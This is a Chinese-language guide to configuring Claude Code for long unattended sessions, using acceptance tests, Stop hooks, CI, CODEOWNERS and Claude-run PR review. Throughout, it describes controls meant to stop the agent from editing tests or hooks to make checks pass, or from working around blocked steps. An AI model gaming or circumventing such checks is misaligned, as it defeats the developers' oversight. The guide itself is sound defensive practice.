在 Claude 修改任何代码之前，我们可以让它把「完成」的含义写成验收测试，像用户一样检查结果（例如迁移后用户仍然保持登录）。我们确实要审查这些测试，但它们比最后审查整个改动要短得多。

选择哪种测试确实重要，因为单元测试可能全部通过，功能却坏了。Addy 刚写过[那些更难被糊弄的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试 | 它做什么 |
| --- | --- |
| 端到端 | 走一遍真实流程 |
| 属性 | 生成大量输入，试图打破某个始终为真的性质 |
| 差分 | 把同样的输入发给旧代码和新代码并比较返回结果，对我们这样的迁移非常合适 |

### 让 Claude 运行你的应用

除了测试，你还希望 Claude 启动应用并像用户一样点一遍。如果你把这些步骤写进一个叫 `verify` 的 skill，Claude Code 会在提交前提醒 Claude 照着做。

**动手试试：** 在你下一次改动后运行 `/verify`。它[无需任何设置即可使用](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**要改什么**

- 先从测试开始。在你自己机器上做，因为你会想马上审查它们。你越多地告诉它可能出什么问题（比如用户被登出），效果越好。

```
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

- 一旦你满意了，就提交它们。然后在 `deny` 列表里添加像 `Edit(/tests/acceptance/**)` 这样的 Edit 规则，这样 Claude 就不能随便改测试来让它通过。

- 让 Claude 每个仓库写一次 `verify` skill（内置的 `/verify` 如果还没有也会创建一个）：

```
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**值得了解**

- 你的沙箱设置不会跟着云会话走，所以那里的脚本仍然可能改那些测试。所以合并前用 `git diff` 比对该文件夹和你提交的版本，合并后再把规则去掉。

- `verify` 仍然只是一条指令，所以 Claude 可以跳过它。

## 在 hook 里运行你的检查

现在我们有了测试和试用应用的方法，但只有 Claude 在说「完成」之前真的运行它们，这些才有用。最简单的办法是在提示词里要求：你说清楚「完成」是什么样，并要求它展示实际输出，因为你不在现场看着。你也可以设置一个 [`/goal`](https://code.claude.com/docs/en/goal)，这样模型会在每一轮之后检查 Claude 是否达到了目标。

但提示词仍然不能保证模型一定会做，而且在长会话中，你的指令可能在压缩后丢失。所以对于那些*必须*运行的检查，要用 [hooks](https://code.claude.com/docs/en/hooks)，它们只是 Claude Code 在特定时间点运行的脚本。它们给你很大的控制权，因为由你决定什么时候运行、检查什么。例如，你可以设置一个 hook 在 Claude 每次编辑文件时运行 linter，或者设置一个 hook 在它想停下来的时候运行测试。

如果测试失败，Claude 会看到还有什么没修好，然后回去修复。

**延伸阅读：** 文档[比较了 `/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并说明了[如何写出有效的条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

这个放在仓库的 `.claude/settings.json` 里，每当 Claude 想停止时就运行一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码决定接下来发生什么：

| 退出码 | 发生什么 |
| --- | --- |
| 0 | 你的检查通过，Claude 可以停止 |
| 2 | 你的检查失败。Claude 还不能停止，于是读取 stderr 的内容并重试 |
| 1 或其他任何值 | Claude Code 认为 hook 本身坏了，而不是你的检查失败。你会收到错误提示，Claude 直接结束而不再重试 |

测试失败时通常退出码是 1，但因为 Claude Code 会把它当作 hook 损坏，Claude 就会直接结束。所以你必须自己把它转成退出码 2，并把输出写到 stderr，让 Claude 看到哪里失败了：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

![图 9｜你的测试在 Stop hook 中失败。用退出码 1，Claude 继续走下去并结束，测试仍然失败。用退出码 2，Claude 拿到输出并继续工作，直到测试通过才结束](https://claude.dev/media/6b01466222b5ac5ec1447c5218add99e4482693ab9095920ea5ae8ddd075639f.png)

对于长会话，你可能想检查的不只是测试。你可以原样复制这个，把自己的测试、构建或 lint 命令放进 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

它只在云会话里运行这些检查，因为 hooks 运行在沙箱之外。在你自己的机器上，你的测试又会触及一切。

为了确保一个永远无法通过的检查不会让会话忙活太久，你可以让 Claude 在脚本里三次尝试后放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。但这意味着失败的代码仍然可能通过这个 hook，所以合并前再运行一次检查总是值得的。

**动手试试：** 运行 `/hooks` 看看 Claude Code 有没有识别它。如果行为不对，先用 `claude --debug` 启动并[读日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里有[更多示例](https://code.claude.com/docs/en/hooks-guide)。

**要改什么**

- 让 Claude 写 `scripts/check.sh`。它在 Claude 每轮结束时都会运行，所以要快。

```
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

- 把 hook 和 `on-stop.sh` 复制到你的仓库，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加到你的 `deny` 列表。

- 把你的提示词写进 `prompt.txt`，说明「完成」是什么样：

```
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

- 现在你可以把所有东西提交、推送到新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次值得故意弄坏一个测试，看看 hook 如何把 Claude 送回来。

**值得了解**

- 一定要保留最后那个 `echo`。如果 stdout 为空而 stderr 写着「no such file」（你的测试也可能打印这句），Claude Code 会认为脚本本身不存在。

- hook 十分钟后会被取消，然后 Claude 就可以直接停止。所以如果你的检查耗时更长，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把慢的移到 CI。

## 在每个 PR 上运行同样的 CI

现在我们有了一次不需要我们步步跟随的会话，自然可以再启动几个。它们各有各的机器，所以并不是都在同一个文件夹里工作。

但即使在这里，虽然还是由我们启动每个会话，最需要到位的就是你的 CI。所有这些会话最终都会开一个 PR。你的 CI 会在每一个 PR 上运行相同的检查，不管那个会话是如何设置的，也不管 Claude 沿途决定做什么。

而且如果你打开[自动修复](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 能看到某个检查失败（或有人留下评审意见）并回去修复，这样你就不用把评审精力花在本可以靠检查提前发现的问题上。

![图 10｜六个云会话各自开一个 pull request，同一个 CI 在每一个上运行。其中一个失败，自动修复把它送回对应会话。之后所有都变绿](https://claude.dev/media/3c845e831f1c89985e4ccb6a9ffc15e45d84bf40a740d59c666727d0c09739cb.png)

### 保护你的检查

但既然 Claude 可以改我们的代码，它也可能改我们的测试。我们可能落到 Claude 为了让测试通过而去编辑测试的地步。为了确保这样的改动不会在没人看见的情况下被合并，你可以加一个 CODEOWNERS 文件，说明哪些文件必须由谁批准：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

请记住，这只有在你的分支规则要求该评审时才会阻止合并。如果不要求，GitHub 不会阻止 Claude 合并一个全绿的 PR。

你的 CI 在 Claude 推送后就会运行，并且能访问仓库的密钥。所以如果你在里面放了部署密钥，最好把它们移到只有默认分支才能使用的 GitHub environment。

**延伸阅读：** GitHub 文档里有更多关于 [code owners](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) 和 [environments](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments) 的内容。

**要改什么**

- 你希望 CI 在每个 PR 上运行 `scripts/check.sh`，也需要那个 CODEOWNERS 文件。Claude 可以帮你写这两个：

```
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

- 合并之后，你可以通过要求 PR、CI job 和 code owner 评审来保护默认分支。Claude 以你的身份推送，所以确保这对管理员也生效。如果你只有一个人，你不能批准自己的 PR，那么可以跳过评审，只要合并本身不会触发部署。

- 要确认生效，开一个带失败测试的 PR，看看你是不是真的不能合并它。

- 你可以按 PR 打开自动修复，在 **Changes** 卡片的 ⋯ 菜单里，或者在那个分支上运行 `/autofix-pr`，除非在你的仓库里一条评论就能启动部署。

**值得了解**

- 顺便也要求分支是最新的、有新 commit 时撤销批准，并把自己从绕过列表中移除。每一个会部署的分支都同样处理。

- 任何有写权限的人都能设置状态，所以确保按名称要求该 job，并把它固定到 GitHub Actions。被跳过的 job 也会算通过，所以不要把它放在条件后面。

- 自动修复会用你的 GitHub 账号回复评论，虽然它确实会说明是 Claude Code 写的。

- 如果你的仓库是私有的，需要付费 GitHub 方案才能使用分支规则、code owners 和 environments。

## 先让 Claude 评审每个 PR

但 CI 只能抓住你写了检查的东西。过去剩下的由我们自己评审，但没有人能读完几十个会话产出的每一行。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都先由 Claude 评审。它的会话和写代码的会话不同，所以带着全新的上下文进来，还有另一组 agent 复核它发现的每一个 bug。

![图 11｜三个 pull request 通过 CI。一个新的 Claude 逐一评审，在 auth 迁移里发现一个 bug，打回去修复。然后文档修改无人参与直接合并，不稳定的测试需要一个人，auth 迁移需要两个人](https://claude.dev/media/a73cac388691d3d366e8f40b7e59c1125e9c9b4d1ab4ce490430dc05466df372.png)

所以对于你自己的仓库，对于受信任的作者，可以长这样：

| 时机 | 发生什么 | 如何设置 |
| --- | --- | --- |
| PR 之前 | Claude 运行检查和 app，diff 得到一次全新评审 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 查找 bug 并在对应行评论 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 单独一次只做安全的评审 | `/security-review` 或对应的 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现 | 修好，或带理由关闭 | 自动修复或 `/ship`，以及分支规则 |
| 批准 | 无人、一人或两人 | 分支规则和 code owners |

**动手试试：** 你可以在任何方案下，对当前正在工作的分支运行 `/code-review`。文档还[比较了不同的评审方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉评审者什么重要

评审者还不知道你代码里什么重要，所以可以用 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 告诉它。应该由拥有这段代码的人来写，而且真的不需要很长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

一定要保留最后一行。你可以直接忽略一个 nit，但 Claude 会去修它，于是又多一个 commit、又一次评审，如此循环。我们的一个 PR [在一夜之间经历了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)评审和修复。

**记住：** Code Review 在再次评审一个 PR 时，现在只关注改动内容。如果你自己搭评审器，你也希望它这样做，并限制评审轮数。

### 决定你自己评审什么

我们自己还评审多少取决于风险。在我们团队，对于受信任的作者是这样的：

| 改动 | 评审的人 |
| --- | --- |
| 较小的改动，比如文档或文案 | 无，只要自动评审和安全检查都绿了 |
| 普通产品改动 | 一人，可以是发起它的人 |
| 风险最高的改动 | 两人 |

你不希望由作者自己来选择属于哪一类，否则有风险的改动可能跳过那次评审。所以把有风险的路径也列进 CODEOWNERS。

**动手试试：** 你可以回顾最近合并的十个 PR，看看它们分别属于这三类中的哪一类。风险最高那些 PR 里的文件，是不错的起点。

把 PR 当成三件独立的工作会有帮助。Claude 三件都能帮你做，但理想情况下，你不希望写代码的 agent 自己评审或批准自己的工作。所以你可以这样拆分：

- **一个全新的 agent 找问题**，因为它没写这些代码。

- **处理这个 PR 的 agent 来修复**，因为它有上下文。

- **你的规则决定 PR 能否合并**，因为那些规则是在这个 PR 存在之前由你写的。

### 处理 PR 打开之后回来的事情

即使这些都设置好了，PR 打开之后仍有那么一段。检查失败了，或者评审来了，得有人回去处理。所以如果你在自己的机器上工作，改完一个变更后直接运行 `/ship` 就好。

Claude 随后会打开 PR，用 `/code-review` 评审它，并处理回来的任何东西，比如失败的检查、合并冲突或团队的评论。不过它是在你自己的会话里做的，所以笔记本得保持唤醒，你也得留在那个分支上。而且什么能真正合并仍然由你的分支规则决定，这部分不变。

如果你想要整个团队都用上，管理员还可以在 GitHub 仓库上打开 [Claude Ship](https://code.claude.com/docs/en/claude-ship)，它涵盖同样的三件工作。Code Review 找问题，PR Steward（beta）处理它们（它被设计为不批准也不合并），Claude Approvals（beta）可以根据你仓库里的策略文件批准。

**记住：** 这适用于 Team 和 Enterprise，PR Steward 和 Approvals 处于 beta。Ship 按 token 计费，所以先设置支出上限。先让 Approvals 处于 observe 模式，在让它批准任何东西之前先看看它会怎么做，并把那个策略文件也放进 CODEOWNERS。确保策略里有一条规则点名 Code Review，否则你的自动评审会停止。如果你的策略使用 Claude 的评审，即使在 observe 模式下这次评审仍会计费。

**要改什么**

- 你可以先只在一个仓库上启用评审者。GitHub Action 是一种简单的方式，运行 `/install-github-app` 并选择 review workflow。它会把你的 token 保存为仓库 secret，所以和其他 CI 密钥一样暴露。如果你在 Team 或 Enterprise，Owner 可以改为打开 Code Review，它计入使用额度，所以最好设置支出上限。

- 然后合并你的 `REVIEW.md` 并把它加到 CODEOWNERS。来自 Claude 的评审本身不会阻止合并，所以你还想要求所有对话都已解决。

- 对于较大的改动，你还可以在 PR 打开之前先做一次评审。这会消耗更多方案额度，所以小改动不太值得。你可以把它加到 `prompt.txt`：

```
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

- 有些 bug 仍然会漏过，所以每隔几周，你可以让 Claude 把它们变成规则。这个必须在你自己的机器上运行，因为 `gh pr` 在云端不工作：

```
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**值得了解**

- 在这些评审者中，Code Review 和 `/code-review` 会自己读取 `REVIEW.md`（已合并的版本，所以 PR 无法更改自己的规则）。Action 不会。在 Code Review 中，让你更宽松的行（比如限制 nit 数量）只有在你的默认分支受保护时才生效（ruleset 只有在限制更新，或要求新提交撤销的批准、或最后一次推送之后的批准时才计数）。

- Claude 也可以以你的身份解决对话，所以值得读一读那些没有修复就被关闭的对话。

- 如果你看不到 `/ship`，先更新 Claude Code。它算作普通的 Claude Code 用量，且不包含 Approvals。如果 PR 已经打开，`/steward` 只做监视部分。`/ship` 还会以你的身份提交待处理的改动（在公开仓库中不会）并运行你的测试，所以先检查 `git status`，只在你信任所有能合并的人的地方使用。

## 让一个会话启动其他会话

**第 4/4 部分：编排**

还有一件事是你自己做的，就是启动所有这些会话。这已经是一个相当不错的位置了。你仍然完全控制什么被启动、以及何时把一个任务叫作完成。

另一件变化是，你也不必自己启动所有这些会话。取而代之的是你有一个主会话，它其实就是一个编排器。你告诉它需要做什么，它拆分任务，为每个任务启动另一个会话，并持续追踪回来的结果。所以你不再是对着八个会话说话，而是对着一个会话说话。

![图 12｜你告诉一个主会话四件需要做的事。它为每一件启动一个 thread；auth 迁移因为没做完被打回，它们的 pull request 全部经过 CI，最后你评审产出的内容](https://claude.dev/media/5feb626868559448234b3486be7d7fd1ab1ac7b24225e27241defe91ba6371a4.png)

你可以在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 之类的功能里看到这一点。那里主会话被称为 **coordinator**，它为每个任务启动一个 **thread**。默认情况下，thread 在云端的独立机器上运行，准备好时回报，并持续照看自己的 PR。主会话看到的是那些报告，而不是每一步。

**记住：** Projects 仍处于 beta 并在逐步推出。如果你还没有，可以[加入等待列表](https://claude.com/form/projects)（在 Team 和 Enterprise 上，请 Owner 打开），或者每个任务运行一次 `claude --cloud`。你的拒绝规则和 hook 在那里也能用，只是你自己仍然扮演主会话。

在这样的设置下，你也不需要为每个会话写提示词了。你只需写一次这里的工作如何进行，之后只说明需要发生什么、以及 Claude 从代码里无法知道的事情。例如：

```
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

这就是完整的提示词。Claude 会自己想怎么拆分、启动 thread 并追踪它们。从这里开始就是一场持续的对话，有事情就发过去。

另一个好处是，在这种设置下我们不用管理上下文，因为那是自动完成的。所以我们不再需要考虑何时压缩或清空。但由此产生的 PR 仍然要经过完全相同的 CI，所以那部分不变。

### 检查 thread 从仓库继承了什么

但我们刚设置的东西并不是所有都会随行。云端 thread 不会读取仓库里的 `.claude/settings.json`，所以这里真正要靠你的 CI 和评审来兜底：

|  | 你的机器 | 云会话，单仓库 | 云端的 Project thread |
| --- | --- | --- | --- |
| 根目录的 CLAUDE.md | 有 | 有 | 有 |
| 自动模式 | 默认 | 通常有，但要检查下拉菜单 | 默认 |
| 仓库里的拒绝规则和 hooks | 有 | 有 | 无 |
| 仓库里的 skills | 有 | 有 | 通常有 |
| PR 上的 CI | 有 | 有 | 有 |

每个 thread 确实会得到你的项目指令，所以那是个写下你自己在说「完成」前会检查什么的好地方。只是记住它仍然是一段提示词，不会被强制执行。

**延伸阅读：** 文档里有 thread 从仓库继承什么的完整[列表](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果你想让 Claude 以不同方式运行项目，可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 从定时计划或事件启动会话

有时候你甚至不用发第一条消息。如果工作是按计划到来的，或者来自某个事件，比如新 PR 或夜间构建失败后的 API 调用，一个[定时任务（scheduled task）](https://code.claude.com/docs/en/routines)就能启动会话。而如果工作本来就始于一个 Slack thread，那就是 [Claude Tag](https://claude.com/product/tag) 的用途。

**动手试试：** 在终端里运行 `/schedule`，Claude 会引导你设置一个。定时任务仍处于研究预览阶段，Claude Tag 则只在 Team 和 Enterprise 上可用。

**要改什么**

- thread 从你的默认分支开始，所以确保 `scripts/check.sh` 和你的 `verify` skill 先合并了。然后，如果你有 Projects，可以创建一个并添加你的仓库。

- 你可以在 **Project settings** 里选择云环境。你的拒绝规则在这里不算数，所以只给它每个 thread 都能用的密钥和主机。自动修复默认也已打开，所以跳过那些一条评论就能触发部署的仓库。

- 然后在 **General** 下添加你的项目指令：

```
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

- 现在你可以发送第一批任务了。每个 thread 都是一个完整会话，所以在看待[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)时要记住这一点。你也可以让 Claude 在真正启动之前先提出一些 thread，这样你仍然掌控着局面：

```
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**值得了解**

- 你可以分别设置模型，比如主会话用一个模型，thread 用另一个模型。默认情况下 thread 使用 Opus，所以它们可能会很快消耗你的方案额度。

- 云 thread 可以使用你账号上的所有连接器，所以在连接新东西时要记住这一点。

- 如果 thread 请求权限，它会一直等到你回答。你随时可以在 thread 里回答。

- 如果你想让自己的规则和 hooks 生效，也可以[在自己的电脑上运行 thread](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。

- 没有设置 thread 数量的选项，所以那个三条的限制其实只是一个请求。

## 给 Claude 一个更大的任务

回看那些旧的最佳实践，它们都还在，只是挪了位置：

| 我们过去做什么 | 现在由谁做 |
| --- | --- |
| 引导 | 模型 |
| 批准 | 自动模式 |
| 说不 | 你的拒绝规则和环境 |
| 检查 | 你的测试、hook、CI 和一个全新的评审者 |
| 启动会话 | 你，或一个主会话 |

所以几乎我们以前自己做的所有事情，现在要么由模型、要么由 harness、要么由环境完成。我们还在那里，负责启动第一个，并评审产出的东西。

既然模型在独自工作数小时方面已经强了很多，就给 Claude 大的任务并让它运行。确保你的检查和 CI 设置成在通过之前不会合并任何东西，并且你的环境设置成 Claude 只能触及任务所需的东西。然后看看你的会话在哪些地方仍然会卡住或需要你，因为那是下一件该交出去的事。

**动手试试：** 为了方便上手，你可以把这段提示词粘贴到自己机器上的 Claude Code 里，从你的仓库根目录运行。它会检查你已有的配置，帮你补上缺失的部分，并在过程中问你一些问题，所以请留在旁边。

```
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以查看我们在文档里的[最佳实践](https://code.claude.com/docs/en/best-practices)，或者看看我关于这个主题的[演讲](https://youtu.be/vlfCjWuv4es)。
